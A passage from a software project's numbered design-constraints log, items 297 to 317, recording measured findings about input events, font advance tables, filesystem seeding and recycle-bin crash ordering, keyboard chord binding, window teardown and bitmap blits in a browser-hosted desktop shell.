    EROFS in `bench/m14-shell/coreutils.py`. And `truncate("/dev/null")` now REACHES a guard in
    `calls.mjs` that was unreachable — it refuses, because the lines below it hand the decision to
    the blob store and a synthetic decision has no blob.

297. **A driven wheel delta is in device pixels, and the `wheel` event reports CSS pixels.**
    `Input.dispatchMouseEvent type=mouseWheel` takes `deltaY` in device px; the listener receives
    `deltaY / devicePixelRatio`. Measured by `bench/m17-wheel/probe.py` over a grid of four deltas
    at three ratios: the device-px hypothesis fits **12 of 12** samples and the CSS-px hypothesis
    fits **4 of 12** — the four at dpr 1, where the two predictions are the same number. At dpr 1.5
    the delivered values are non-integer (40 → 26.667, 100 → 66.667), which rules out a clamp;
    `bench/m16-resize/probe.py` had recorded 120 → 60 and 120 → 120 and two samples at one
    dispatched value cannot tell those apart.
    **So a check must not dispatch a constant delta and assert a constant offset.** That is
    numerically right at dpr 1 and wrong by the ratio everywhere else, with every expectation green
    — the failure M11 and M12 each paid a milestone for (constraint 264) and M16 paid a unit defect
    for. A driver scales its delta by the ratio it is driving at, or asserts against the delta the
    page actually received. The ABI is unaffected: `WEV_WHEEL` carries surface px (constraint 248).

298. **The wheel transport does not coalesce a small burst, so the kernel's coalescing is the
    kernel's — and a large unpaced one it does, so a driver must pace and count.**
    Twelve wheel events dispatched back-to-back arrive as twelve `wheel` events, at dpr 1, 1.5 and
    2 alike — `bench/m17-wheel/probe.py`'s burst row, 12 → 12 at every ratio. This is the
    permission M17's coalescing proof needs: it asserts `queued: 1, coalesced: 299` over a
    300-notch stream, and that arithmetic only credits the kernel if 300 events reached the page.
    **And it is true of 12 and false of 300, which the proof itself found.** A non-passive `wheel`
    listener makes the compositor hand each event to the main thread and WAIT for the ack, and
    events that arrive unacked are coalesced before script sees them. Measured on `www/m17.html`:
    an unpaced 300-notch stream into the window held by `files --no-drain` arrived as **75
    records**; the same 300 into a DRAINING window arrived as 285-300, because the repaints pace
    it. **A 10 ms gap between notches delivers 300 of 300**, which is what `WHEEL_GAP_MS` is. The
    headline stands as the permission it was measured for and NOT as a general claim: a driver that
    bursts must assert what the page ROUTED, which `thePageRoutedEveryNotch` does.

299. **A `WEV_KEY` is either bytes or a keysym, and `a == 0` is the discriminator — chosen after
    reading every reader, not before.** A key the browser gives no text for — an arrow, Home, End,
    a Page key, a function key — was dropped at `if (!bytes) return` in `src/wm/winhost.mjs`, so no
    process in this system could receive one. A keysym rides the record `a = 0`, `c = WKEY_*`, dense
    from 1 so that a zeroed record cannot decode as one, and `keysymOf` in `src/abi.mjs` is the one
    place the discriminator is read.
    **The hazard was a reader that treats an empty byte array as printable**, because `keyBytesOf`
    answers `[]` for a length outside 1..4. `grep -rn keyBytesOf src/bin/` is the measurement
    `docs/PLAN-SHELL.md` §M18 scheduled, and it was run first: **eight call sites across seven
    programs**, and every one guards — `img` and `paint` on `bytes.length !== 1`, `winopen` on
    `bytes.length === 1`, `term` and `editor` on `bytes.length === 0`, `files` on
    `bytes.length === 1`, and `top` decodes to a string and compares it against letters, where
    `[]` decodes to `""`. The eighth, `winopen`'s `describe`, renders `''`. No caller reads an empty
    array as a key, so the discriminator is free; had one done so the fallback was a `mods` bit,
    which is why the grep came before the ABI.
    **Enter, Tab and Backspace are bytes and must stay bytes.** `bytesForKey` already spells them
    10, 9 and 127 (`src/wm/terminal.mjs`), and a keysym row for any of them would take the key away
    from all of them. The two spaces are disjoint by construction, asserted both ways in `selfTest`,
    and a keysym past `WKEY_MAX` reads as 0 rather than as a number a program would switch on.
    **Which is also why Enter cannot be the clause that proves any of this.** Enter reaches a
    process on an unmodified tree, so an Enter assertion is green with the keysym table absent. The
    assertable pair is an arrow MOVING a cursor and Enter then opening the row the arrow reached.
    `www/m18.html` proof 2.

300. **A click count is the platform's, and it rides the event that carries it — `mousedown`, never
    `pointerdown`.** A double-click has a threshold the reader configured, so a program that timed
    two presses itself would disagree with every other application on their machine; the browser
    publishes the answer as `event.detail`, and `WPTR_CLICK2`/`WPTR_CLICK3` carry it on the DOWN
    record only — `detail` is meaningful on the UP as well, and a program reading both would open
    a row twice for one gesture.
    **But a pointer event does not carry it.** Measured by `bench/m18-keys/clickcount.py`, which
    takes a pointer capture exactly as `WinHost.#wirePointer` takes one:

    | event | Firefox 156 | Chrome |
    | --- | --- | --- |
    | `pointerdown` | `[0, 0]` | `[0, 0]` |
    | `mousedown` | `[1, 2]` | `[1, 2]` |
    | `mouseup` | `[1, 2]` | `[1, 2]` |
    | `click` | `[1, 2]` | `[1, 2]` |
    | `dblclick` | `[2]` | `[2]` |

    Both engines agree, so this is not an engine quirk to work around, it is where the count lives.
    The explanation — that a pointer event's `detail` is specified as 0 rather than as a click
    count — is read off [Pointer Events Level 3](https://www.w3.org/TR/pointerevents3/) and was not
    re-derived here.
    **A DOWN record built from `pointerdown.detail` therefore carries no count at all, in any
    engine.** `src/wm/winhost.mjs`'s `#wirePointer` did exactly that, and the cost is measured:
    `scripts/check.py --only m18` is **15 of 38 expectations red** with `presses: 7` and
    `dblclicks: 0` in the program's own account, and two of M18's three negative controls **refuse
    to score** — `no-handler-table` and `keysym-as-byte` name 7 and 9 clauses they claim hold and
    cannot. `bench/m18-keys/firefox-keys.py` reports the same in the second engine.
    **The line number was dropped from the citation above and the identifier put in its place.**
    It named code that no longer exists — the defect was fixed in that same listener — so the anchor
    could only ever drift, and M35's edits to the file moved it onto an unrelated `textarea`.
    `scripts/check_links.py` reported it as a new suspect, which is that check working.
    **The fix is a listener and not an algorithm**: keep `pointerdown` for `setPointerCapture` and
    `el.focus()`, and read the bits off a `mousedown` listener on the same element. `send` reads
    only `clientX/clientY/buttons/modifiers`, all present on a MouseEvent, and `pointerdown` fires
    before `mousedown`, so the DOWN-then-UP record order is unchanged.

301. **A page's entry point must sit below every declaration it reads, and the harness path is not
    the product path.** `www/m17.html` called `main()` about 800 lines above the
    `const LIVE_PROGRAMS` its live branch hands to `stageDesktop`. `main()` runs synchronously and
    reaches `live()` before its first `await`, so the bare URL threw `Cannot access
    'LIVE_PROGRAMS' before initialization` in BOTH engines — a blank desktop at the URL a reader
    opens, with the whole registered suite green. **Why green: the suite loads `?proofs=1`**, and
    that branch does not touch the binding until the module has finished evaluating.
    `bench/m17-wheel/firefox-scroll.py` found it by being the first gate to load that URL.
    **Below every declaration is the only position in which an entry point cannot be in a dead
    zone.** `scripts/check_pages.py` cannot find this one: `node --check` parses and does not
    execute (constraint 288), and a TDZ error is a runtime error. What catches it is a gate that
    loads the bare URL — `bench/shell-landing/firefox-landing.py` and
    `bench/m18-keys/firefox-keys.py` both do.

302. **A published advance table is exact for a monospaced run and a strict upper bound for a
    proportional one, and the difference is what a program may do with it.** The renderer owns the
    font; a process owns no measuring capability and must not be given one (constraint 41), so
    `/dev/advance` publishes per-family, per-size glyph widths as DATA and a program sums them.
    Measured by `bench/m19-advance/probe.py`, which replays a real `DL_TEXT` op through
    `src/wm/surface.mjs`'s own `Surface` and then measures **in the context the renderer left** —
    the font string appears nowhere in the measurement path. Chrome 158 and Firefox 156, dpr 1 /
    1.5 / 2, 95 code points × 4 variants × 17 sizes from 10 to 26 px, with a second sweep over
    26–48 px in `results-sizes-26-48.json` agreeing on every clause:

    | claim | measured |
    | --- | --- |
    | a MONO run equals the sum of its advances | **0.0000 px** over 2,448 samples, both engines, all three ratios — and again over a further 1,152 samples at 26–48 px |
    | a PROPORTIONAL run does not | worst **13.2147 px** — `LT-WAVY.TXT` at 26 px, sum 168.6953 against measured 155.4806. It grows with the size: 24.375 px by 48 px |
    | …and the error has one sign | signed range **−13.2147 .. +0.0000 px**: `sum >= measured`, always |
    | …how large that is relative to the string | worst **8.555%** (`LT-WAVY.TXT` at 22 px, 142.5333 against 131.3000) |
    | one table serves both engines and all three ratios | worst **0.4522 px**, inside the 0.5 px the plan asked for |
    | …and it is ENGINE-shaped, not RATIO-shaped | **0.0000 px** within one engine across dpr 1 / 1.5 / 2 |
    | …and one code point carries that cross-engine worst | the **SPACE**, U+0020. The largest of the other 94 is 0.0208 px; a midpoint table would halve the space to 0.2261 px |
    | a per-SIZE table is necessary, not per-family | scaling one row by size errs **1.6768 px** |

    **So the permitted question is "will this definitely fit?" and the forbidden one is "exactly how
    wide is this?"** The renderer kerns, which is why the sum is never narrow; a layout decision
    taken on the sum truncates slightly EARLY and can never overflow its column, and that asymmetry
    is the only reason a non-exact table is usable. `advanceWidth` in `src/abi.mjs` carries the rule
    and answers **null** — not a guess — for an unpriced size or a non-ASCII character.
    **The table being engine-shaped rather than ratio-shaped is the opposite of what this project's
    own bills predicted** (constraints 264, 297, and M11's band), and it follows from the unit:
    `measureText` runs in the canvas's own coordinate space, so a table indexed in SURFACE px needs
    no dpr dimension. Indexing it in CSS px would have reintroduced every one of those defects.

303. **A table indexed by a size needs a declared set of sizes, because the renderer has none — and
    the set must be derived with the rounding the programs actually use.**
    `const size = Math.max(1, op.a2 | 0)` (`src/wm/surface.mjs`) accepts any positive i32, so "per
    size the renderer offers" is not a closed set. `TEXT_SIZES` in `src/abi.mjs` is that set —
    `(10, 11, 12, 13, 15, 17, 18, 20, 22, 24, 26)`, SURFACE px, frozen — and it is DERIVED:
    `Math.round(css * ratio)` over the CSS sizes programs draw at today (`src/bin/files.mjs` and
    `src/bin/top.mjs`) times the ratios {1, 1.5, 2}. **A size outside the set has NO ROW, on
    purpose**, so a program drawing at one lays out with `DLT_ELLIPSIS` alone rather than with a
    wrong advance, and the renderer still accepts it.
    **The rounding is a trap and it cost one wrong set.** `Math.round` is half-UP; Python's `round`
    is half-to-EVEN. 11 CSS px at dpr 1.5 is 16.5 → **JS 17, Python 16**. A Python-derived set
    publishes a row nothing draws at and omits one two programs do, and it fails SILENTLY because
    an undeclared size falls back by design.

304. **A hover coalesces and a drag's move must not, and the record itself is what tells them
    apart.** A hover carries no commitment: only its latest position matters (constraint 223's tail
    replacement). A drag's motion samples are a GESTURE — the kernel owns the session (243) and a
    dropped sample is a path the target never saw — so they must all queue. The discriminator is
    **`c`, which carries `event.buttons`**:
    `!(mods & (WPTR_DOWN | WPTR_UP)) && !(ev.c | 0)` is a hover, and a drag's move fails the second
    term by the record's own contents rather than by the kernel inferring anything about a session.
    `WPTR_MOVE` is deliberately NOT tested — `src/kernel/wins.mjs` does not import it and must not
    come to depend on a bit the page chooses.
    **And the merge test must compare the full `mods` word**, not a masked part of it. `WPTR_LEAVE`
    is a `WEV_POINTER` whose `mods` is exactly that bit; a merge test that ignored the other bits
    would let a following hover swallow the leave, and a program would keep a lit row for a pointer
    that has gone. Full equality also collapses two consecutive leaves, which is correct.

305. **A cursor a process asks for is a number in a closed enum, never a string the page puts in
    CSS.** `cursor` takes `url(...)`, and a `url(...)` is a fetch — so a process that could hand the
    page a cursor keyword could make the page request an arbitrary address. `WIN_SET_CURSOR`
    therefore carries a `WCUR_*` value, dense 0..7 with `WCUR_MAX = 7`; the kernel refuses anything
    above it with **-EINVAL**; and the page renders a keyword it reads out of `WCUR_CSS[v]` in
    `src/abi.mjs`. A value outside the array's range is DROPPED by the page and counted, so the two
    refusals are independent and a check asserts each separately.
    **There is no `wait` cursor, and that is a design choice and not an omission.** A whole-screen
    busy cursor is a claim about the system that one process must not be able to make;
    `WCUR_PROGRESS` is the bounded form. **`WCUR_DEFAULT` is 0 because a window is born with it**:
    an unset cursor must mean the ordinary arrow, which is what `win.el.dataset.cursor` being
    ABSENT distinguishes from its being `"0"`.

306. **A seed is not a reseed, and the difference is the fresh-volume signal. Constraint 28, at a
    new door.** The session's tree is a writable copy of the read-only base, copied into the
    journaled volume ONCE (`docs/DECISIONS.md` D40, `src/kernel/seed.mjs`). A second copy over a
    reader's edited tree is silent data loss presented as a successful boot. Seeding a FRESH volume
    is not reseeding, because `Store.mount` already writes an initial superblock on one
    (`src/kernel/store.mjs:246`). The gate is one expression, `maySeed`, and it is three conjuncts
    because there are three failure worlds to tell apart:
    `store.report.mountable === MOUNT_FRESH && store.mode === MOUNT_RW && !!store.vfs`.
    **No conjunct is redundant, and that was measured over six mount worlds** by driving the real
    `Store` through a Map-backed IO surface under plain Node (`bench/m19a-seed/probe.mjs`, 21
    clauses). After a successful fresh mount `mode` is `rw` exactly as for a POPULATED volume
    (`store.mjs:258`, `:276`), so `mode` alone admits the volume this constraint is about.
    `Store.mount` OVERWRITES `report.mountable` to `MOUNT_RO` on two FRESH-volume paths — a refused
    blob-directory listing (`:221-224`) and a refused initial superblock write (`:254`) — so a gate
    written on `fsck()`'s own answer admits the measured `floor-unknown` world, which carries a VFS
    and reports `ro`/`ro`. And the boot-lock arm (`:184-192`) returns a report with NO VFS at all.
    **`!store.readOnly` is the expression a reader reaches for first, and it is the defect.** It is
    true in `fresh` AND in `populated`; `node bench/m19a-seed/probe.mjs --control` substitutes it
    and the run then reports a seed over a volume that already holds a tree — 19 of 21 clauses.
    **The copy is staged and published by one rename**, so a reader's tree either is the whole base
    or does not exist, and a half-copy left by a page killed mid-copy is REPORTED under
    `SEED_STAGING` and never removed. **`scripts/check.py --negative reseed-always` is the world
    that proves the gate holds** — it drops the freshness conjunct and moves the destination aside
    in the SERVED copy, and the second boot loses the edit the first made: 6 of 44 expectations red,
    38 intact. **It takes two patches and not one, which is itself a finding:** dropping the gate
    alone loses no data, because `VFS.rename` answers ENOTEMPTY onto a non-empty directory
    (`src/fs/vfs.mjs:663`), so an ungated second seed copies 39 files, fails its rename, rolls back
    and leaves the tree alone.
    **A refusal is asserted by errno name, never by number, because this ABI is not Linux's.** The
    numbers are WASI preview1's (`docs/ABI.md` §Errors): `EEXIST` is **20** here, `ENOTDIR` 54,
    `EACCES` 2, `EROFS` 69. This milestone's first bench draft asserted 17 for EEXIST and FAILED
    over a correct refusal; the clause reads `errnoName` now.

307. **A signed field in an unsigned record gets one accessor that undoes it, never a sentinel
    every reader must remember.** `WEV_*` records are read with `getUint32` because a key event's
    inline bytes, a resize's cell counts and a `where` flag word are all unsigned
    (`decodeWinEvent`, `src/abi.mjs`). Some fields of some record types are not, and each such
    field has exactly ONE place its sign is restored, exported from `src/abi.mjs`. There are three:
    `pointerAt` (a pointer's x/y — a capture keeps delivering moves after the pointer leaves the
    surface, so a negative x is the NORMAL case and reads back as 4,294,967,289), `wheelAt` (the
    deltas and not the position), and **`itemAt` (`WEV_ITEM`'s index and not its `where`)**.
    M8's critic found a pointer coordinate read raw (constraint 225); M20's dismissal is `WEV_ITEM`
    with `a = -1`, which reads back as `4294967295`.
    **The alternative was an unsigned `0xffffffff` sentinel and it is refused**, because it asks
    every reader to remember that `a` is unsigned on this record type and signed one type over. The
    kernel still WRITES the sentinel, so the asymmetry is real and the accessor is the only place it
    is paid. **The test is `index < 0`, not `index === -1`**, so a second reason to close a menu
    with nothing chosen is another negative value rather than a second comparison at every call
    site. **The self-test must round-trip the sentinel through the codec and not assert the accessor
    on a literal**: `itemAt({a: -1, c: 0})` returns `-1` whether or not the field is unsigned, so a
    clause written that way is green on a build where the accessor is dead code. `src/abi.mjs`'s
    selfTest encodes with `encodeWinEvent`, decodes with `decodeWinEvent`, asserts the raw field
    really is `4294967295`, and only then asserts `itemAt` gives `-1`.

308. **A menu is page-side chrome, because `overflow: hidden` clips a surface and a menu must
    escape its window.** `.window-body` is `overflow: hidden` (`src/wm/aero.mjs:401`, `:409`), so a
    popup a process draws into its own surface is CUT at the client rectangle: a menu raised near
    the bottom of a frame silently loses its last rows. There is no clean fix inside the surface —
    the clip is what keeps a scrolled row from painting over its own header (constraint 294).
    So `win_menu` hands the kernel ROWS and the page draws the popup, which is `win_items`' division
    (D39, constraint 275) at a different moment. Activation comes back as `WEV_ITEM` on the fd the
    caller is parked on, the kernel validates the index against the list IT is holding, and the page
    decides nothing.
    **`--negative menu-in-surface` is the world that demonstrates it, and it is the widest control
    in this suite**: `src/bin/files.mjs --menu-in-surface` draws its own popup into its surface
    instead, and 46 of `check_m20`'s 61 expectations turn, 15 intact. It is wide because a program
    drawing its own menu raises no `win_menu` at all, which is why the failing set is named one by
    one in `_MENU_IN_SURFACE_FAILS`.
    **The clause that carries it asserts the popup extends past `.window-body`'s rectangle,
    downwards, as a geometry read** — not that a popup exists. A popup that exists and fits proves
    nothing about the clip.
    **The clip is now the whole argument, and it did not used to be.** `CLAUDE.md` listed three
    things a process could not draw a shell with: hover, a menu that outlives a button press, and a
    rubber band. **M19 delivered hover** — a buttonless `WPTR_MOVE` with `c = 0` (constraint 223) —
    so that leg is gone. What remains is the clip, plus the fact that a menu must survive the
    release of the button that raised it while `win_menu`'s caller is parked on one reply.

## What M21 measured

309. **A durable fact a repair needs must live where the integrity field is, and on this volume
    that means a journal record and not file data.** A journal record, the superblock and the image
    each carry a CRC-32 (`src/fs/journal.mjs:10`, `src/fs/superblock.mjs:56`, `src/fs/image.mjs:53`)
    and **a blob carries none**: `blobName` is `${ino}.${gen}` and
    `grep -n "crc\|checksum" src/kernel/store.mjs` returns nothing. So a fact held as a file's bytes
    is neither detectably corrupt nor reachable by `scripts/fsfuzz.py`'s three-second gate.
    **The recycle bin's origin record is a symlink for that reason and not for tidiness.**
    `vfs.symlink` stores its `target` verbatim in ONE journal record and applies no `NAME_MAX` to
    it, so the whole origin path is CRC-covered and inside the fuzz gate; the delete's time is the
    record's own `t`. A delete is then **two** records. A regular-file sidecar costs **three**, is
    outside both the CRC and the gate, and adds a half-state the symlink does not have — **765
    `empty-origin` cases** where the CREATE landed and the COMMIT did not. Measured in
    `bench/m21-bin/probe.mjs`: four candidate designs × both orders, torn at every truncation
    offset and every single-bit flip, replayed through the real `VFS.applyOp` under fsck's own
    stop-at-first-rejection rule, plus restore's two orders and the record codec's own 6,153-case
    fuzz — **26,403 cases in 0.54 s**.
    **The design that encodes the origin into the bin entry's filename is rejected, and it is the
    only one with no half-state at all** — one record, 1,504 cases, nothing reachable but `complete`
    and `nothing`. `NAME_MAX = 255` kills it: an escaped byte costs three, so the longest path
    **guaranteed** to fit is 85 bytes, and under `/home/nchafy/` the encoded prefix is 19 bytes
    leaving 234 for a filename. **A filename of 235..255 bytes is legal today and could not be
    deleted** — `/home/nchafy/<255 n's>` is 268 path bytes, encodes to 274, `fits: false`. A verb
    that refuses on a name the filesystem accepts is a worse bill than a stranded record a sweep
    reclaims. So a reserved directory plus an origin record is enough and the bin needs no inode
    flag.

310. **A bin entry pointing at absent bytes is a lie a reader cannot see, so the tear order is part
    of the design — and restore's order is forced where delete's is a judgement.** Both halves of
    a torn delete are recoverable. `origin-first` leaves `shownUnrestorable: 0` and
    `strandedOrigin: 1260`; `payload-first` leaves `1125` and `0` (`bench/m21-bin/probe.mjs`, the
    symlink design, 2,386 cases per order). Neither destroys bytes, so the order is chosen on what a
    reader is shown: **origin-first's half-state shows them nothing wrong** and is swept by the same
    readdir join that lists the Bin, while payload-first's shows a row whose Restore must refuse by
    name. **A restore's order is not a judgement.** The bytes MUST go home FIRST and the origin
    record MUST be dropped SECOND: the other order left **1,260 of 2,017** cases with bytes in the
    Bin that nothing names, and no later pass can repair that because the one fact needed to repair
    it is the fact that was lost. That is the **only irreversible half-state** the whole 26,403-case
    sweep found, and it is in restore and not in delete.
    **The bin's listing must therefore be `readdir` of the bin directory with the origin store as a
    lookup, never the reverse.** `node bench/m21-bin/probe.mjs --control` carries the world where
    the join is inverted — the `index-driven` family — and `invisible` goes from 0 to **1,125**:
    bytes a reader can neither see nor reclaim. With the join in the right direction every
    reachable half-state is nameable by two directory reads: `unreconcilable: 0` in **16,216**
    cases.

311. **`rename(2)` here clobbers a plain destination and frees the occupant's inode, so a restore
    onto an occupied path must be pre-checked in userland and refused by name. No tear is needed
    for this one.** `vfs.rename` has no `RENAME_NOREPLACE`. It refuses a rename over a directory,
    over a non-empty directory and on a type mismatch (`src/fs/vfs.mjs:658-667`), and over a plain
    file it refuses **nothing**: `applyOp`'s RENAME arm deletes the standing entry, decrements
    `nlink` and frees the inode, in ONE journal record. Measured — `renameRefused: null`,
    `freedInode: 8`, `clobbered: true`, `needsATear: false`
    (`bench/m21-bin/probe.mjs` → `verdict.renameReplacesSilently`). So the file a reader created in
    the meantime is destroyed **silently** by a restore that trusts the filesystem, and the
    pre-check is `src/bin/files.mjs`'s own `lstat` before the rename, answering **EEXIST** and
    naming the origin path. **The probe asserts the clobber is still present**: if the VFS ever
    grows a refusal, the run says to re-derive the pre-check rather than leaving a dead branch.
    `scripts/check.py --negative restore-overwrites` is the world with the pre-check dropped — 8
    expectations red, 64 intact — and the reader's file is destroyed in it.

312. **A chord a page receives is not a chord a page may have. The second reading is what the host
    does when the page cancels nothing, and it must be taken per engine.** `keydown` arriving with
    the right `code` and the right modifiers says only that the chord is *deliverable*. The host may
    act as well — and then one press gives two behaviours with nothing on screen saying so. **A
    chord whose host action only a `preventDefault` suppresses is borrowed, not free**, and the day
    a browser makes that binding uncancellable the shell's gesture stops working with no error
    thrown anywhere. So freedom is five clauses and not one — received, modifiers intact, `code`
    intact, `preventDefault` honoured, and the host quiet — and the fifth needs its own run with the
    listener cancelling nothing, a **per-chord positive control**.
    Measured in `bench/m22-switch/probe.py`: 25 candidates × 2 engines × 2 runs, Chrome 158 over
    `scripts/cdp.py` and Firefox 156 over `scripts/bidi.py`, each chord dispatched into a served
    fixture that logs `code`, the modifier word, `isTrusted`, `cancelable`, `defaultPrevented` and
    `blur`/`visibilitychange` counters. Committed: `bench/m22-switch/results-headless.json`,
    `results-headed.json`, `results-controls-headless.json`.
    **What it found, and the split is not where the plan expected it.** Every one of the 25 is
    *delivered* in both engines, so a probe that only listened would have reported all 25 free. The
    uncancelled run separates them: in Chrome **Alt+Tab**, **Alt+Shift+Tab** and **F6** read
    `host: "stopped"`, and **Shift+F6** reads `free: false, host: "anyway"` — the host acting even
    when the page cancels. Firefox's blur half is unreadable (it reports no focus even before a
    chord), so its `visibilitychange` half is read and the Chrome reading is the binding one. **14
    of 25 qualify** — Alt+`, Ctrl+`, Ctrl+F6, Alt+Shift+`, Ctrl+Shift+` and Alt+1..9. The other 7
    are rejected on their documented consumers (Ctrl+Tab, Ctrl+Shift+Tab, Ctrl+Alt+Tab, Meta+Tab,
    Alt+Escape, Ctrl+Escape, Alt+Space) and not on a measurement.
    **A measurement over a channel that delivers nothing reads as "the host took everything", so the
    whole table is gated behind a bare `5` keydown that MUST arrive.** Headed Chrome on this machine
    delivers no key at all; the gate catches that and the run refuses, where an ungated probe would
    have reported 25 taken chords and killed R22. `--prove-failure` runs three controls, each moving
    one named column: `nodispatch` (25 of 25 rows `received: no`), `nomods` (24 of 25 lose `mods`),
    `nopreventdefault` (0 of 25 `prevented`, and Chrome's `hostQuiet` falls from 25 to 21).
    **`src/wm/chords.mjs` is the one table, and the disqualified set is data in it** — `BLOCKED`,
    each row with its measured `why`, asserted at module load to be disjoint from the bound set
    **and from the bound set's labels**, because a row bound to Backquote and labelled "Alt+Tab"
    passes every other clause. **A menu must publish the accelerator the dispatcher listens for**:
    the shell's labels are read off `labelFor` and never written out. `takeChord` calls
    `preventDefault` itself, so the match and the cancel cannot come apart. **D41** is the decision.

313. **A key chord must be bound to `KeyboardEvent.code` and never to `key`, because the two engines
    disagree about `key` on a shifted chord.** Measured: Shift+Backquote arrives in Firefox 156 as
    `key: "~"` and in Chrome 158 over CDP as ``key: "`"``; **both** deliver `code: "Backquote"`
    (`bench/m22-switch/probe.py`, the `alt-shift-backquote` and `ctrl-shift-backquote` rows read
    `keyOk: false` in Firefox and `true` in Chrome; reproduced through the real shell by
    `bench/m22-switch/firefox-shell.py` → `keyDisagrees`). So a dispatcher matching
    ``event.key === "`"`` works in Chrome, silently misses Alt+Shift+` in Firefox, and **leaves
    every Chrome expectation green**.
    `code` is a physical position and `key` is what the layout and the modifiers made of it, which
    is why the keysym table (constraint 299) binds the other way round: `KEYSYM_BY_KEY` reads
    `event.key` precisely so an AZERTY keyboard does not send the keysym of the key in that
    position. **A chord is a gesture and a keysym is a character.** `chordAt` reads `code` and the
    modifier word and nothing else, and the modifier word is `WinHost.modifierBits`'. The match is
    on an **exact** modifier word and not a superset, or Alt+Shift+` also fires Alt+` and the
    reverse chord is unreachable.

314. **A save that writes to the window fd reports a success that did not happen, and every drawing
    clause holds while it does.** `src/bin/editor.mjs`'s "save and close" wrote `[saved]` to the
    **window** fd and never to the file, and it shipped that way from M9 to M22. The reason it
    survived: **nothing a reader or a check can see is wrong in that world.** `commitSave` returns
    the document's length, so the byte count is right, the title follows the path, the Save As
    dialog names the destination it will not write, and the screen says `[saved N byte(s) to P]` —
    the only false reading is in the filesystem. `scripts/check.py --negative save-to-window-fd` and
    `src/bin/editor.mjs --save-to-window-fd` are that world: it turns **4 byte clauses of 73 and
    leaves all five drawing clauses green** in Chrome, and in Firefox turns exactly ONE of 32 —
    `theBytesAreInTheFileWhenItIsReopened` (`bench/m22-switch/firefox-shell.py --prove-failure`,
    25 green → 24).
    **So a save's check must re-open the file and read the bytes back, and a reported count is not
    evidence.** The only assertion capable of failing is a fresh `open` in a process that did not do
    the writing. The control's asymmetry is declared in its `Expect(failed=)`.

## What M22's dispatcher and M23 found

315. **A shell chord must be taken on the capture phase. A bubble-phase listener on the shell is
    behind every focused widget in the tree, so the widget eats the chord first — and cancelling it
    does not help.** `preventDefault` stops the BROWSER, not the page: a chord the shell matches and
    cancels still reaches the focused window's own handler, and `src/wm/terminal.mjs` listens on its
    own `pre`, deeper in the tree and therefore earlier in the bubble. Measured, with the dispatcher
    first written bubble-phase: `prevented: true`, `switches: 0`, `where: 'terminal'`,
    `screenGrew: 1` — the chord was cancelled, the terminal had already turned it into bytes, and
    Alt+\` arrived in the reader's shell as a backtick (`--only m22` PROOF 3). Capture runs
    ancestor-first, so a listener registered with `true` on the shell's own container sees the chord
    before any window can, and `stopPropagation` MUST go with it.
    **The match must still be a no-op for an unbound key**: a capture listener sits above every
    keystroke in the page, so `takeChord` returning null MUST return without touching the event.
    `src/wm/taskbar.mjs` is the site and not `src/wm/winhost.mjs`, the predicted one: `#keys` is the
    funnel both window kinds reach, and by the time it runs the terminal's handler has already run.
    **And the phase moves what a harness can see, which is a second bill.** `defaultPrevented`
    cannot be read in the listener that might cancel the event, so a driver that wants it reads it
    in a LATER listener — and `stopPropagation` on the capture phase means a bubble-phase observer
    on `window` is never called at all. After the dispatcher moved to capture,
    `bench/m22-switch/firefox-shell.py`'s `theChordWasCancelledSoTheHostCannotHaveIt` reads
    `prevented: false` on a chord that WAS cancelled, in a run whose `switches` moved. **`prevented:
    false` there is the absence of a reading, not a reading of absence** — the event object is
    retained in the recorder's own `Map` and is still readable after the dispatch returns.
    **A shell cannot count a taken chord by what reached a window.** `WinHost.keyCounts()` sums the
    keys that reached a WINDOW's widget and a taken chord reaches none, so the shell counts its own
    (`stats.trustedChords` / `syntheticChords`) and a check asserts the SPLIT — four bound chords
    taken by the shell, two unbound ones still reaching a window. One total cannot tell "the
    dispatcher ran" from "the dispatcher ate everything".

316. **Constraint 14's "close fds, destroy windows" is two steps, and the second cannot be delivered
    by the last `close` — because fd inheritance means the dying process is not the last holder.**
    `F_WIN.close` runs on the last close of a DESCRIPTION, `spawnChild` inherits EVERY fd of the
    caller into the child with window fds included, and one description held by two processes has
    `refs === 2`. So a process with one living child is reaped with its window's `refs` above zero,
    `F_WIN.close` never runs, `WinMgr.destroyTree` is never reached, and the frame, its published
    rows and its tray icon stay on screen after the process behind them is gone. **Reachable from
    userland without trying**: `src/bin/desktop.mjs` spawns every program a reader starts, so on the
    shipped desktop ANY running program kept the desktop's window alive. Measured —
    `[{t: 'reaped', pid: 1, kind: 1}]` out of the kernel and **no `win-destroy`**, `wentMs: -1`,
    with `theRowIsTheDesktopProcesses` and `theTrayDrewExactlyOneStatusIcon` both GREEN
    (`www/m22.html` PROOF 5).
    **So teardown must destroy the windows the dying process created, keyed on the creator and not
    on the holders.** `WinMgr.reapPid(pid)` is that step, called from `teardown()` in
    `src/kernel/kernel.mjs` after the fd walk — one `destroyTree` per root so the documented owner
    cascade still reaches another process's child windows, idempotent, counted apart as
    `stats.reapedWindows`. The creator is the right key for the reason a surface is: nobody else can
    draw to the window, read its events, answer its close request or publish its rows. An HEIR keeps
    its inherited fd and the description keeps answering — a `WEV_DESTROYED` record and -EHOSTGONE
    thereafter.
    **And the dying process's park must be pruned before the -EHOSTGONE replies go out.** Teardown
    answers the dying process's inflight call FIRST, so replying to that slot again bumps SEQ and
    decrements G_INFLIGHT a second time and breaks the `issued == replied` identity `check_syscall`
    asserts. `Window.destroy` therefore calls `#prune()` before it walks `waitingReaders`.

317. **Pixels must not travel inline in a display list. An image op names a kernel-owned payload by
    fd, and the kernel validates it with the header codec it already has — not with a decoder.** A
    display-list record is 32 bytes, of which six i32 arguments are reachable, so 24 bytes of
    payload is **six pixels** — worse than one `DL_FILL_RECT` each, which is the 256-fill-rect icon
    R26 exists to remove. `DL_BLIT: 8` takes a **data-object fd** in `a2` and a signed destination
    in `a0`, `a1`, and carries **no destination extent**: the extent is the payload's own
    `BMP_W`/`BMP_H`. A data object's payload is already kernel-owned and refcounted (constraints
    240, 241), so the bytes are where the renderer needs them without the kernel ever knowing a
    format: it validates with `decodeBitmap`, constraint 293's rule applied unchanged.
    **A blit has five distinct ways to be wrong and each owes its own errno**, because a single "it
    refused" passes for a refusal for the wrong reason: **EBADF** no such fd (and a negative one),
    **EINVAL** an fd on something that is not an `F_DATA`, **ENOTSUP** an object that never offered
    `DOBJ_BITMAP`, **ENOENT** offered and never written, **EBADMSG** present and `decodeBitmap`
    refuses it. `EBADMSG` is **9** here, WASI preview1's number and not Linux's (constraint 306). A
    batch holding one bad blit is refused WHOLE, and each fd is resolved once per batch so one
    sprite drawn N times is one fetch.
    **The renderer owes a second counter, and it is the only signal that separates two identical
